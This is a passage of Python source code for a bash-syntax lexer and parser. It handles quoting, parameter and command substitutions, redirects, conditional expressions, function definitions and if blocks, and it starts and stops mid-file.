        binding: str | None = None
        if reference is not None:
            binding = _positional_value(int(reference), dirs)
        elif name and name != "IFS":
            binding = dirs.assignments.get(name)
        if name in names and word == "":
            removed = True
        elif (
            name in names
            and separators
            and binding
            and _NON_LITERAL.isdisjoint(binding)
        ):
            fields.extend(part for part in re.split(separators, word) if part)
        elif (
            "IFS" in names
            and "IFS" not in dirs.assignments
            and _IFS_REFERENCE.search(token)
            and "${" not in _IFS_REFERENCE.sub("", token)
        ):
            pieces = _IFS_REFERENCE.split(token)
            fields.extend(
                _shown_word(piece, literals, dirs) for piece in pieces if piece
            )
        else:
            fields.append(word)
    if removed and fields and _is_redirect(fields[0], {}):
        # No command word is left, so the redirects run without a command.
        fields.insert(0, ":")
    return fields


def _parameter_end(text: str, index: int, quote: str) -> int | None:
    """Find the closing brace, ignoring braces within nested shell expansions."""
    quotes = [(quote, quote)]
    while index < len(text):
        char = text[index]
        outer, quote = quotes[-1]
        if char == "\\" and quote != "'":
            index += 2
            continue
        if quote != "'":
            if text.startswith("${", index):
                quotes.append((quote, quote))
                index += 2
                continue
            if text.startswith("$(", index) or (
                not quote and text.startswith(("<(", ">("), index)
            ):
                end = _balanced_paren(text, index + 1)
                if end is None:
                    return None
                index = end
                continue
            if char == "`" and (backticks := _BACKTICK_BODY.match(text, index)):
                index = backticks.end()
                continue
        if char == "}" and quote == outer:
            quotes.pop()
            if not quotes:
                return index + 1
        elif char == quote:
            quotes[-1] = (outer, "")
        elif not quote and char in "\"'":
            quotes[-1] = (outer, char)
        index += 1
    return None


def _name_continuation(char: str) -> bool:
    return char.isascii() and (char.isalnum() or char == "_")


def _concat_extends_name(text: str, index: int, *, double: bool) -> bool:
    """True when quote removal glues another name character onto ``$NAME``."""
    length = len(text)
    single = False
    while index < length:
        char = text[index]
        if single:
            if char == "'":
                single = False
                index += 1
                continue
            return _name_continuation(char)
        if char == "\\" and not double and index + 1 < length:
            return _name_continuation(text[index + 1])
        if char == "'" and not double:
            single = True
            index += 1
            continue
        if char == '"':
            double = not double
            index += 1
            continue
        return _name_continuation(char)
    return False


def _guard_parameter_names(text: str) -> str:
    """Brace ``$NAME`` when the next quoted piece would extend the name.

    Bash ends an unbraced name at a quote, then concatenates the next piece:
    ``"$F"fig`` is ``${F}fig``. Quote removal before that split makes the
    lexer see ``$Ffig`` and the read disappears.
    """
    parts: list[str] = []
    index = 0
    length = len(text)
    single = False
    double = False
    while index < length:
        char = text[index]
        if single:
            parts.append(char)
            if char == "'":
                single = False
            index += 1
            continue
        if (
            char == "\\"
            and index + 1 < length
            and (not double or text[index + 1] in '"\\$`')
        ):
            parts.append(text[index : index + 2])
            index += 2
            continue
        if char == "'" and not double:
            single = True
            parts.append(char)
            index += 1
            continue
        if char == '"':
            double = not double
            parts.append(char)
            index += 1
            continue
        if text.startswith("${", index):
            end = _parameter_end(text, index + 2, '"' if double else "")
            if end is not None:
                parts.append(text[index:end])
                index = end
                continue
        if (
            char == "$"
            and index + 1 < length
            and text[index + 1] not in "{('\"`"
            and (name := _VARIABLE_NAME.match(text, index + 1))
            and _concat_extends_name(text, name.end(), double=double)
        ):
            parts.append("${" + name.group(0) + "}")
            index = name.end()
            continue
        parts.append(char)
        index += 1
    return "".join(parts)


def _record_nested_regex_quantifiers(
    text: str, start: int, end: int, found: set[int]
) -> None:
    """Mark regex quantifiers in ``text[start:end]`` with absolute offsets.

    Command substitutions are copied into the surrounding text before they
    run, so an interval inside ``$([[ label =~ (a){2,3} ]])`` has to be
    recorded here. The outer brace pass would otherwise turn it into two words.
    """
    if start >= end or not _REGEX_INTERVAL.search(text, start, end):
        return
    local: set[int] = set()
    _protect_shell_literals(
        text[start:end],
        group_braces=True,
        capture_substitutions=True,
        regex_quantifier_offsets=local,
    )
    found.update(start + offset for offset in local)


def _protect_shell_literals(
    text: str,
    *,
    group_braces: bool = False,
    capture_substitutions: bool = False,
    parameter_quote: str | None = None,
    comment_starts: list[int] | None = None,
    syntax_offsets: list[int] | None = None,
    syntax_only: bool = False,
    conditional_expression: bool = False,
    regex_quantifier_offsets: set[int] | None = None,
) -> tuple[str, dict[str, str]]:
    """Keep quoted literals and attached descriptors intact through shlex.

    Optionally record shell list operators and group opens in the original text.
    """
    # Quantifier offsets must refer to the original, unmodified source.
    if parameter_quote is None and regex_quantifier_offsets is None:
        text = _guard_parameter_names(text)
    marker = "\0literal"
    while marker in text:
        marker += "_"
    protected = {
        char: f"{marker}{index}\0" for index, char in enumerate("$=;&|()<>\n#`")
    }
    if group_braces:
        # A quoted comma cannot separate brace-list alternatives. Keeping it
        # distinct lets the executor see which lists survived the brace pass.
        protected.update({char: f"{marker}quoted{char}\0" for char in "*?[]{}~`,"})
        protected["!"] = f"{marker}bang\0"
        protected["time"] = f"{marker}time\0"
        protected["-p"] = f"{marker}timing\0"
    if capture_substitutions:
        protected["-"] = f"{marker}quoted-\0"
    if syntax_only:
        # A quoted or escaped extglob introducer is literal, even before "(".
        protected.update({char: f"{marker}quoted{char}\0" for char in "@+"})
    literal_quote = f"{marker}quote\0"
    braces = {char: f"{marker}brace{char}\0" for char in "{}"} if group_braces else {}
    literals = {value: key for key, value in protected.items()}
    literals.update({value: key for key, value in braces.items()})
    if syntax_only:
        literals[literal_quote] = ""
    parts: list[str] = []
    quote = parameter_quote or ""
    word_start = True
    # Patterns can consume shell punctuation as part of their words.
    in_conditional = conditional_expression
    conditional_command_start = True
    compound_name = False
    pattern_start: int | None = None
    regex_operand = False
    pattern_depth = 0
    case_scan = _CaseBraceScan() if regex_quantifier_offsets is not None else None
    word_scan = _WordBraceScan() if regex_quantifier_offsets is not None else None
    index = 0
    while index < len(text):
        char = text[index]
        if (
            char == "#"
            and not quote
            and word_start
            and parameter_quote is None
            and not pattern_depth
        ):
            if comment_starts is not None:
                comment_starts.append(index)
            end = text.find("\n", index)
            if end == -1:
                end = len(text)
            # The execution parser needs the newline as a list separator.
            parts.append(" " if group_braces else text[index:end])
            index = end
            continue
        if char == "\\" and quote != "'" and text.startswith("\\\r\n", index):
            index += 3
            continue
        if char == "\\" and quote != "'" and index + 1 < len(text):
            nxt = text[index + 1]
            if nxt == "\n":
                # A continuation leaves the preceding word fragment adjacent.
                index += 2
                continue
            if syntax_only and not quote:
                parts.append(literal_quote)
            if nxt in protected and (not quote or nxt in "$`"):
                parts.append(protected[nxt])
            elif syntax_only and quote and nxt in protected:
                # A retained backslash in double quotes leaves the next
                # character quoted.
                parts.append(char + protected[nxt])
            else:
                parts.append(char + nxt)
            if group_braces and not in_conditional and word_start and not quote:
                conditional_command_start = False
                if word_scan is not None:
                    word_scan.escaped_word()
            word_start = False
            index += 2
            continue
        if group_braces and not quote and not pattern_depth:
            opened_conditional = in_conditional
            if case_scan is not None:
                case_scan.feed(
                    text,
                    index,
                    word_start=word_start,
                    command_start=conditional_command_start,
                    in_conditional=in_conditional,
                )
            if (
                pattern_start is not None
                and index >= pattern_start
                and (char in " \t\r\n)&" or (char == "|" and not regex_operand))
            ):
                pattern_start = None
                regex_operand = False
            if word_start:
                if _CONDITIONAL_DELIMITER.match(text, index):
                    in_conditional = char == "[" and conditional_command_start
                    conditional_command_start = False
                    pattern_start = None
                    regex_operand = False
                elif in_conditional and (
                    pattern := _CONDITIONAL_PATTERN_START.match(text, index)
                ):
                    pattern_start = pattern.end()
                    regex_operand = pattern["operator"].endswith("~")
            if case_scan is not None and opened_conditional != in_conditional:
                if in_conditional:
                    case_scan.nest += 1
                elif case_scan.nest:
                    case_scan.nest -= 1
            if word_scan is not None and not in_conditional:
                word_scan.feed(text, index, word_start=word_start)
            if not in_conditional:
                # A literal [[ argument to a simple command does not put the
                # following words in conditional pattern syntax.
                if char in "();&|\n":
                    conditional_command_start = True
                    compound_name = False
                elif word_start and char not in " \t\r":
                    if compound_name:
                        compound_name = False
                    elif conditional_command_start and (
                        prefix := _CONDITIONAL_COMMAND_PREFIX.match(text, index)
                    ):
                        compound_name = prefix.group() in {"function", "coproc"}
                    else:
                        conditional_command_start = False
        if capture_substitutions and quote != "'":
            if syntax_only and text.startswith("${", index):
                parameter_end = _parameter_end(text, index + 2, quote)
                if parameter_end is None:
                    raise _InvalidShellSyntax(text[index:])
                placeholder = f"{marker}{len(literals)}\0"
                literals[placeholder] = _SyntaxParameter(
                    "${...}", text[index:parameter_end], quote
                )
                parts.append(placeholder)
                index = parameter_end
                word_start = False
                continue
            # In execution-mode conditionals, adjacent opening parentheses
            # are nested tests and must retain their operand substitutions.
            if (
                not conditional_expression
                and (syntax_only or not in_conditional)
                and not pattern_depth
                and not regex_operand
                and not quote
                and word_start
                and text.startswith("((", index)
            ):
                arithmetic_end = _arithmetic_end(text, index)
                if arithmetic_end is not None:
                    if syntax_offsets is not None:
                        syntax_offsets.append(index)
                    placeholder = f"{marker}{len(literals)}\0"
                    literals[placeholder] = _ArithmeticExpression(
                        text[index + 2 : arithmetic_end - 2]
                    )
                    parts.append(f" {placeholder} ")
                    index = arithmetic_end
                    word_start = False
                    continue
            substitution_end: int | None = None
            expansion = "${...}"
            expansion_type: type[_ShellExpansion] = _ShellSubstitution
            if char == "$" and (
                conditional := _CONDITIONAL_PARAMETER.match(text, index)
            ):
                substitution_end = _parameter_end(text, conditional.end(), quote)
                expansion_type = _ConditionalParameter
                if substitution_end is not None and not any(
                    marker in text[conditional.end() : substitution_end]
                    for marker in _SUBSTITUTION_OPENERS
                ):
                    substitution_end = None
            elif (
                text.startswith("$((", index)
                and (substitution_end := _arithmetic_end(text, index + 1)) is not None
            ):
                expansion = "$((...))"
                expansion_type = _ArithmeticExpansion
            elif text.startswith("$(", index):
                substitution_end = _balanced_paren(text, index + 1)
            elif not quote and text.startswith(("<(", ">("), index):
                substitution_end = _balanced_paren(text, index + 1)
                expansion = "__procsub__"
            elif char == "`" and (backticks := _BACKTICK_BODY.match(text, index)):
                substitution_end = backticks.end()
            if substitution_end is not None:
                # Arithmetic text is copied through unchanged; its own pass
                # sees any nested conditional. Other expansions are expanded
                # in place, so quantifiers inside them need absolute offsets.
                if (
                    regex_quantifier_offsets is not None
                    and expansion_type is not _ArithmeticExpansion
                ):
                    opener = 1 if text.startswith("`", index) else 2
                    _record_nested_regex_quantifiers(
                        text,
                        index + opener,
                        substitution_end - 1,
                        regex_quantifier_offsets,
                    )
                placeholder = f"{marker}{len(literals)}\0"
                literals[placeholder] = expansion_type(
                    expansion, text[index:substitution_end], quote
                )
                parts.append(placeholder)
                index = substitution_end
                word_start = False
                continue
            if syntax_only and (
                text.startswith("$(", index)
                or (not quote and text.startswith(("<(", ">("), index))
                or char == "`"
            ):
                raise _InvalidShellSyntax(text[index:])
            if syntax_offsets is not None and (
                text.startswith("$(", index)
                or (not quote and text.startswith(("<(", ">("), index))
            ):
                syntax_offsets.append(index + 1)
        pattern_character = False
        if (
            case_scan is not None
            and not quote
            and char == "{"
            and (in_conditional or case_scan.preserve)
            and _brace_list(text, index) is not None
        ):
            # A brace list here is one conditional word, case subject, or case
            # pattern. Expanding it would split the compound around it.
            assert regex_quantifier_offsets is not None
            regex_quantifier_offsets.add(index)
        elif (
            word_scan is not None
            and not quote
            and not in_conditional
            and not pattern_depth
            and char in "{["
            and word_scan.keeps(text, index)
        ):
            # An assignment word or a redirect target is not split into words.
            assert regex_quantifier_offsets is not None
            regex_quantifier_offsets.add(index)
        if group_braces and in_conditional and not quote:
            if (
                regex_quantifier_offsets is not None
                and regex_operand
                and pattern_start is not None
                and index >= pattern_start
                and char == "{"
                and _REGEX_INTERVAL.match(text, index)
            ):
                # Regex repetition bounds are not shell brace expansions.
                regex_quantifier_offsets.add(index)
            if char == "(" and (
                pattern_depth
                or (
                    pattern_start is not None
                    and index >= pattern_start
                    and (
                        regex_operand
                        or (parts and parts[-1] in {"@", "*", "?", "+", "!"})
                    )
                )
            ):
                pattern_depth += 1
            pattern_character = bool(pattern_depth) or (
                not syntax_only
                and regex_operand
                and pattern_start is not None
                and index >= pattern_start
                and char == "|"
            )
            if char == ")" and pattern_character:
                pattern_depth -= 1
            if char == "]" and pattern_character:
                # Brackets in a pattern operand cannot close the conditional.
                char = protected[char]
            elif pattern_character and not syntax_only:
                # The execution lexer must keep pattern punctuation and
                # whitespace inside the operand rather than split commands.
                if char in _SHELL_PUNCTUATION:
                    char = protected[char]
                elif char in " \t\r":
                    char = "\\" + char
        if quote:
            if char == quote:
                quote = ""
            elif char == "-" and "-" in protected:
                char = protected[char]
            elif quote == "'" or char not in "$`":
                char = protected.get(char, char)
        elif char in "\"'":
            quote = char
            if syntax_only:
                parts.append(literal_quote)
        elif char == "#":
            char = protected[char]
        elif (
            char in braces
            and word_start
            and (index + 1 == len(text) or text[index + 1] in _SHELL_WORD_BREAKS)
        ):
            # Only an unquoted standalone brace can delimit a command group.
            char = braces[char]
        elif (
            group_braces
            and word_start
            and (timing := _TIMING_WORD.match(text, index))
            and (timing.end() == len(text) or text[timing.end()] in _SHELL_WORD_BREAKS)
        ):
            parts.append(protected["time"])
            word_start = False
            index = timing.end()
            continue
        elif (
            group_braces
            and word_start
            and (timing := _TIMING_OPTION.match(text, index))
            and (timing.end() == len(text) or text[timing.end()] in _SHELL_WORD_BREAKS)
        ):
            parts.append(protected["-p"])
            word_start = False
            index = timing.end()
            continue
        elif word_start and "0" <= char <= "9":
            redirect = _FD_REDIRECT.match(text, index)
            if redirect is not None:
                operator = redirect[2].replace("\\\n", "")
                # ``<(`` / ``>(`` is part of the word. Brace expansion rewrites
                # ``{2,3}<(cmd)`` into ``2<(cmd)`` before this lexer runs, and
                # bash does not retokenize the glued digit as descriptor ``2<``.
                if operator in {"<", ">"} and text.startswith("(", redirect.end()):
                    redirect = None
            if redirect is not None:
                placeholder = f"{marker}{len(literals)}\0"
                descriptor = redirect[1].replace("\\\n", "")
                operator = redirect[2].replace("\\\n", "")
                literals[placeholder] = _DescriptorRedirect(operator, descriptor)
                parts.append(f" {placeholder} ")
                index = redirect.end()
                continue
        if (
            not quote
            and syntax_offsets is not None
            and (
                (char == "(" and word_start)
                or char == ";"
                or text.startswith(("&&", "||"), index)
            )
        ):
            syntax_offsets.append(index)
        parts.append(char)
        # Even the parenthesis that closes a pattern belongs to the word.
        word_start = not quote and not pattern_character and char in _SHELL_WORD_BREAKS
        index += 1
    return "".join(parts), literals


def _restore_shell_word(word: str, literals: dict[str, str]) -> str:
    if "\0literal" in word:
        if word in literals:
            return literals[word]
        for marker, char in literals.items():
            word = word.replace(marker, char)
    return word


def _word_expansions(
    words: list[str], literals: dict[str, str]
) -> Iterator[tuple[int, str, _ShellExpansion]]:
    for word in words:
        if "\0literal" in word:
            matches = [
                (offset, marker, expansion)
                for marker, expansion in literals.items()
                if isinstance(expansion, _ShellExpansion)
                and (offset := word.find(marker)) >= 0
            ]
            yield from sorted(matches)


def _parameter_branch_runs(
    name: str, colon: str, operator: str, known: _Assignments | None
) -> bool:
    # Missing bindings may come from the caller's environment.
    if known is None or name not in known:
        return True
    binding = known[name]
    present = bool(binding) if colon else binding is not None
    return present == (operator == "+")


def _word_substitutions(
    words: list[str],
    literals: dict[str, str],
    known: _Assignments | None = None,
    *,
    include_folded: bool = False,
) -> Iterator[_ShellSubstitution]:
    scopes = [_word_expansions(words, literals)]
    while scopes:
        match = next(scopes[-1], None)
        if match is None:
            scopes.pop()
            continue
        _, _, expansion = match
        if isinstance(expansion, _FoldedSubstitution):
            if include_folded and all(
                _parameter_branch_runs(*condition, known)
                for condition in expansion.conditions
            ):
                yield expansion
            continue
        if isinstance(expansion, _ShellSubstitution):
            yield expansion
            continue
        if isinstance(expansion, _ArithmeticExpansion):
            body = expansion.source[3:-2]
            quote = ""
        else:
            conditional = _CONDITIONAL_PARAMETER.match(expansion.source)
            assert conditional is not None
            if not _parameter_branch_runs(
                conditional[1], conditional[2], conditional[3], known
            ):
                continue
            body = expansion.source[conditional.end() : -1]
            quote = expansion.quote
        word, nested = _protect_shell_literals(
            body,
            capture_substitutions=True,
            parameter_quote=quote,
        )
        if include_folded:
            nested.update(
                (marker, item)
                for marker, item in literals.items()
                if isinstance(item, _FoldedSubstitution)
            )
        scopes.append(_word_expansions([word], nested))


def _is_redirect(word: str, literals: dict[str, str]) -> bool:
    return not isinstance(word, _LiteralRedirect) and (
        word in _REDIRECTS
        or word == "&>>"
        or isinstance(literals.get(word), _DescriptorRedirect)
    )


def _take_array_assignment(
    tokens: list[str], index: int, literals: dict[str, str], *, strict: bool = False
) -> tuple[str, int] | None:
    assignment = _ASSIGN_WORD.fullmatch(tokens[index])
    if assignment is None or assignment[3] or index + 1 >= len(tokens):
        return None
    opener = tokens[index + 1]
    if opener == "()":
        return _ArrayAssignment(tokens[index] + opener, ()), index + 2
    if opener != "(":
        return None
    start = index + 2
    for end in range(start, len(tokens)):
        token = tokens[end]
        if token == ")":
            elements = tuple(tokens[start:end])
            array = " ".join(elements)
            return _ArrayAssignment(f"{tokens[index]}({array})", elements), end + 1
        if token in (_WORD_STOP - {"\n"}) | {"()"} | _CASE_TERMINATORS or _is_redirect(
            token, literals
        ):
            break
    if strict:
        raise _InvalidShellSyntax(opener)
    return None


def _restore_command_word(
    token: str, literals: dict[str, str], expanded: str | None = None
) -> str:
    word = _restore_shell_word(token if expanded is None else expanded, literals)
    if _is_redirect(word, {}) and not _is_redirect(token, literals):
        return _LiteralRedirect(word)
    return word


def _restore_redirect_target(
    operator: str, token: str, literals: dict[str, str], known: _Assignments | None
) -> str:
    expanded = _expand_names(token, known) if known is not None else token
    target = _restore_shell_word(expanded, literals)
    if operator not in {"<<", "<<<"} and _lexed_brace_list(token):
        # The brace pass leaves a target's list whole. Bash expands it to
        # several words and reports an ambiguous redirect.
        return _AmbiguousTarget(target)
    if operator not in {"<&", ">&"}:
        return target
    unresolved = any(_word_expansions([expanded], literals)) or not (
        _NON_LITERAL.isdisjoint(re.sub(r"\0literal[^\0]*\0", "", expanded))
    )
    return _DescriptorTarget(target, move=token.endswith("-"), unresolved=unresolved)


def _restore_words(
    tokens: list[str], literals: dict[str, str], dirs: "_Dirs"
) -> list[str]:
    words: list[str] = []
    source = iter(tokens)
    for token in source:
        word = _shown_word(token, literals, dirs)
        words.append(word)
        if _is_redirect(token, literals) and (target := next(source, None)) is not None:
            words.append(
                _restore_redirect_target(word, target, literals, dirs.assignments)
            )
    return words


def _argument_indexes(words: list[str], literals: dict[str, str]) -> Iterator[int]:
    """Locate arguments in source tokens, skipping redirect operators and targets."""
    tokens = iter(enumerate(words))
    for index, word in tokens:
        if _is_redirect(word, literals):
            next(tokens, None)
        else:
            yield index


def _move_leading_redirects(words: list[str], literals: dict[str, str]) -> list[str]:
    """Drop temporary assignments and put the executable before its redirects."""

    start = 0
    redirects: list[str] = []
    while start < len(words):
        word = words[start]
        if _is_redirect(word, literals) and start + 1 < len(words):
            redirects.extend(words[start : start + 2])
            start += 2
        elif _ASSIGN_PREFIX.match(word):
            # A prefix assignment is temporary when an executable follows.
            start += 1
        else:
            break
    if not start or start == len(words) or _is_redirect(words[start], literals):
        return words
    if not redirects:
        return words[start:]
    end = next(
        (
            index
            for index in range(start + 1, len(words))
            if _is_redirect(words[index], literals)
        ),
        len(words),
    )
    return [*words[start:end], *redirects, *words[end:]]


def _open_brace(braces: dict[str, str]) -> str:
    return braces.get("{", "{")


def _close_brace(braces: dict[str, str]) -> str:
    return braces.get("}", "}")


def _skip_timing_prefix(tokens: list[str], index: int, literals: dict[str, str]) -> int:
    """Skip a leading ``time`` keyword and its optional ``-p`` and ``--``.

    ``time`` alone, with nothing after it, stays the command. The keyword does
    not change the pipeline status it prefixes.
    """
    if index >= len(tokens) or literals.get(tokens[index]) != "time":
        return index
    after = index + 1
    if after < len(tokens) and literals.get(tokens[after]) == "-p":
        after += 1
    if after < len(tokens) and literals.get(tokens[after], tokens[after]) == "--":
        after += 1
    if after >= len(tokens):
        return index
    return after


def _pipeline_prefix(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
) -> tuple[int, bool]:
    """Consume timing and negation prefixes of an entire pipeline."""
    negated = False
    while index + 1 < len(tokens):
        if tokens[index] == "!":
            negated = not negated
            index += 1
            continue
        after = _skip_timing_prefix(tokens, index, literals)
        if after == index or tokens[after] in _LIST_END | _PIPES:
            break
        index = after
    return index, negated


def _function_header(
    tokens: list[str],
    index: int,
    braces: dict[str, str],
    literals: dict[str, str],
    *,
    strict: bool = False,
) -> tuple[str, int] | None:
    brace = _open_brace(braces)
    keyword = tokens[index] == "function"
    name_index = index + keyword
    opener = name_index + 1
    if tokens[opener : opener + 1] == ["()"]:
        opener += 1
    elif tokens[opener : opener + 2] == ["(", ")"]:
        opener += 2
    elif not keyword:
        return None
    while opener < len(tokens) and tokens[opener] == "\n":
        opener += 1
    if strict:
        if (
            opener >= len(tokens)
            or tokens[name_index] in _WORD_STOP | {"()", brace, _close_brace(braces)}
            or _is_redirect(tokens[name_index], literals)
        ):
            raise _InvalidShellSyntax(tokens[index])
        return tokens[name_index], opener
    # The body is any compound command, not only a brace group.
    if opener >= len(tokens) or not (
        tokens[opener] in {brace, "(", "[["}
        or tokens[opener] in _COMPOUND_PARSERS
        or isinstance(literals.get(tokens[opener]), _ArithmeticExpression)
    ):
        return None
    name = tokens[name_index]
    if (
        not name
        or name in _WORD_STOP
        or (name.startswith("\0") and not (keyword and literals.get(name) == "time"))
    ):
        return None
    return name, opener


def _take_trailing_redirects(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    closing: str,
) -> tuple[list[str], int]:
    redirects: list[str] = []
    while (
        index + 1 < len(tokens)
        and _is_redirect(tokens[index], literals)
        and tokens[index + 1] not in _WORD_STOP
        and tokens[index + 1] != closing
    ):
        redirects.extend(tokens[index : index + 2])
        index += 2
    return redirects, index


def _parse_arithmetic_piece(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    closing: str,
) -> tuple[_Piece, int] | None:
    if not isinstance(literals.get(tokens[index]), _ArithmeticExpression):
        return None
    redirects, end = _take_trailing_redirects(tokens, index + 1, literals, closing)
    return _Piece("arith", [tokens[index]], redirects=redirects), end


_CONDITIONAL_BINARY_OPERATORS = frozenset(
    {
        "=",
        "==",
        "!=",
        "=~",
        "<",
        ">",
        "-eq",
        "-ne",
        "-lt",
        "-le",
        "-gt",
        "-ge",
        "-nt",
        "-ot",
        "-ef",
    }
)
_CONDITIONAL_UNARY_OPERATORS = frozenset(
    {
        "-a",
        "-b",
        "-c",
        "-d",
        "-e",
        "-f",
        "-g",
        "-h",
        "-k",
        "-L",
        "-N",
        "-O",
        "-G",
        "-p",
        "-r",
        "-S",
        "-s",
        "-t",
        "-u",
        "-v",
        "-w",
        "-x",
        "-z",
        "-n",
        "-o",
        "-R",
    }
)


def _conditional_word_end(
    expression: list[str], index: int, *, regex: bool = False
) -> int:
    """Consume one operand, including punctuation within patterns and regexes."""
    if index >= len(expression) or (
        all(char in _SHELL_PUNCTUATION for char in expression[index])
        and not (regex and expression[index] in {"(", "|", "||"})
    ):
        raise _InvalidShellSyntax("conditional operand")
    while index < len(expression):
        token = expression[index]
        index += 1
        if token == "(":
            # The opener belongs to an extglob or regex operand. Parentheses
            # within it may themselves contain whitespace and alternation.
            balance = 1
            while index < len(expression) and balance:
                part = expression[index]
                balance += (part == "(") - (part == ")")
                index += 1
            if balance:
                raise _InvalidShellSyntax(token)
        if index == len(expression):
            break
        following = expression[index]
        if not isinstance(following, _JoinedSyntaxToken):
            break
        if following == "(":
            if not regex and not token.endswith(("@", "*", "?", "+", "!")):
                break
        elif not (regex and following in {"|", "||"}) and all(
            char in _SHELL_PUNCTUATION for char in following
        ):
            break
    return index


def _conditional_expression_tokens(tokens: list[str]) -> list[str]:
    """Split punctuation runs into conditional operators and group delimiters."""
    expression: list[str] = []
    for token in tokens:
        if all(char in _SHELL_PUNCTUATION for char in token):
            parts = re.findall(r"&&|\|\||[();&|<>\n]", token)
            for offset, part in enumerate(parts):
                joined = (
                    parts[offset - 1] != "\n"
                    if offset
                    else isinstance(token, _JoinedSyntaxToken)
                )
                expression.append(_JoinedSyntaxToken(part) if joined else part)
        else:
            expression.append(token)
    return expression


def _validate_conditional_expression(
    expression: list[str], literals: dict[str, str]
) -> None:
    """Check conditional terms and their enclosing logical expressions."""
    index = 0
    groups = 0
    needs_term = True
    while index < len(expression):
        token = expression[index]
        if token == "\n":
            index += 1
            continue
        if needs_term:
            if token == "!":
                index += 1
                continue
            if token == "(":
                groups += 1
                index += 1
                continue
            arithmetic = literals.get(token)
            if isinstance(arithmetic, _ArithmeticExpression):
                # The general lexer treats adjacent opening parentheses as an
                # arithmetic command. In a conditional term they are groups.
                source, nested = _protect_shell_literals(
                    arithmetic,
                    group_braces=True,
                    capture_substitutions=True,
                    syntax_only=True,
                    conditional_expression=True,
                )
                words = _lex_shell(source, track_adjacency=True)
                if words is None:
                    raise _InvalidShellSyntax(token)
                _validate_conditional_expression(
                    _conditional_expression_tokens(words), nested
                )
                index += 1
                needs_term = False
                continue
            index = _conditional_word_end(expression, index)
            # The lexer also protects the unquoted -p option for time.
            if token in _CONDITIONAL_UNARY_OPERATORS or literals.get(token) == "-p":
                index = _conditional_word_end(expression, index)
            elif (
                index < len(expression)
                and (operator := expression[index]) in _CONDITIONAL_BINARY_OPERATORS
            ):
                index = _conditional_word_end(
                    expression, index + 1, regex=operator == "=~"
                )
            elif index < len(expression) and expression[index] == "\n":
                # An implicit single-word test needs a delimiter immediately.
                # Explicit tests and closed groups allow a following newline.
                raise _InvalidShellSyntax(expression[index])
            needs_term = False
        elif token == ")" and groups:
            groups -= 1
            index += 1
        elif token in {"&&", "||"}:
            needs_term = True
            index += 1
        else:
            raise _InvalidShellSyntax(token)
    if needs_term or groups:
        raise _InvalidShellSyntax("conditional expression")


def _conditional_end(tokens: list[str], opener: int, literals: dict[str, str]) -> int:
    """Find the closing delimiter and validate the conditional syntax."""
    try:
        end = tokens.index("]]", opener + 1)
    except ValueError as error:
        raise _InvalidShellSyntax(tokens[opener]) from error
    _validate_conditional_expression(
        _conditional_expression_tokens(tokens[opener + 1 : end]), literals
    )
    return end + 1


def _parse_conditional_piece(
    tokens: list[str],
    index: int,
    literals: dict[str, str],
    closing: str,
    *,
    strict: bool = False,
    redirects: bool = True,
) -> tuple[_Piece, int] | None:
    """Parse ``[[ ... ]]`` and, optionally, the redirects that follow it."""
    try:
        end = _conditional_end(tokens, index, literals)
    except _InvalidShellSyntax:
        if strict:
            raise
        return None
    trailing: list[str] = []
    after = end
    if redirects:
        trailing, after = _take_trailing_redirects(tokens, end, literals, closing)
    words = tokens[index:end]
    if strict:
        return _Piece("cmd", words, redirects=trailing), after
    # Conditional comparisons are operands. Actual redirects after the closing
    # delimiter retain their shell meaning.
    words = [_LiteralRedirect(word) if word in {"<", ">"} else word for word in words]
    return _Piece("cmd", [*words, *trailing]), after


def _parse_function_piece(
    tokens: list[str],
    index: int,
    depth: int,
    braces: dict[str, str],
    literals: dict[str, str],
    closing: str,
    *,
    strict: bool = False,
    terminators: frozenset[str] = frozenset(),
) -> tuple[_Piece, int] | None:
    header = _function_header(tokens, index, braces, literals, strict=strict)
    if header is None or depth >= 64:
        return None
    name, opener = header
    token = tokens[opener]
    if token not in {"(", _open_brace(braces)}:
        parser = _COMPOUND_PARSERS.get(token)
        if parser is not None:
            parsed = parser(
                tokens, opener, depth + 1, braces, literals, closing, strict=strict
            )
        elif token == "[[":
            parsed = _parse_conditional_piece(
                tokens, opener, literals, closing, strict=strict, redirects=False
            )
        else:
            parsed = _parse_arithmetic_piece(tokens, opener, literals, closing)
        if parsed is None:
            if strict:
                raise _InvalidShellSyntax(token)
            return None
        piece, index = parsed
        body = [(";", _Pipeline([piece], False))]
    else:
        end = ")" if token == "(" else _close_brace(braces)
        body, index = _parse_list(
            tokens, opener + 1, braces, literals, depth + 1, end, strict=strict
        )
        if index >= len(tokens) or tokens[index] != end or (strict and not body):
            if strict:
                raise _InvalidShellSyntax(end)
            return None
        index += 1
    redirects, index = _take_trailing_redirects(tokens, index, literals, closing)
    if (
        strict
        and index < len(tokens)
        and tokens[index] not in _LIST_END | _PIPES | {")", closing} | terminators
    ):
        raise _InvalidShellSyntax(tokens[index])
    return _Piece("func", [name], body, redirects=redirects), index


def _parse_if_piece(
    tokens: list[str],
    index: int,
    depth: int,
    braces: dict[str, str],
    literals: dict[str, str],
    closing: str,
    *,
    strict: bool = False,
) -> tuple[_Piece, int] | None:
    if depth >= 64:
        return None
    index += 1
    clauses: list[tuple[list[tuple[str, _Pipeline]], list[tuple[str, _Pipeline]]]] = []
    while index < len(tokens):
        cond, index = _parse_list(
            tokens,
            index,
            braces,
            literals,
            depth + 1,
            closing,
            terminators=frozenset({"then", "fi"}),
            strict=strict,
        )
        if index >= len(tokens) or tokens[index] != "then":
            return None
        index += 1
        body, index = _parse_list(
            tokens,
            index,
            braces,
            literals,
            depth + 1,
            closing,
            terminators=frozenset({"elif", "else", "fi"}),
            strict=strict,
        )
        if strict and (not cond or not body):
            return None
        clauses.append((cond, body))
        if index < len(tokens) and tokens[index] == "elif":
            index += 1
            continue
        break
    alternate: list[tuple[str, _Pipeline]] = []
    if index < len(tokens) and tokens[index] == "else":
        index += 1
        alternate, index = _parse_list(
            tokens,
            index,
            braces,
            literals,
            depth + 1,
            closing,
            terminators=frozenset({"fi"}),
            strict=strict,
        )
        if strict and not alternate:
            return None
    if index >= len(tokens) or tokens[index] != "fi":
        return None
    index += 1
    redirects, index = _take_trailing_redirects(tokens, index, literals, closing)
    return (
        _Piece("if", [], clauses=clauses, alternate=alternate, redirects=redirects),
        index,
    )


def _parse_loop_piece(
    tokens: list[str],
    index: int,
    depth: int,
    braces: dict[str, str],
    literals: dict[str, str],
    closing: str,
    *,
    strict: bool = False,
) -> tuple[_Piece, int] | None:
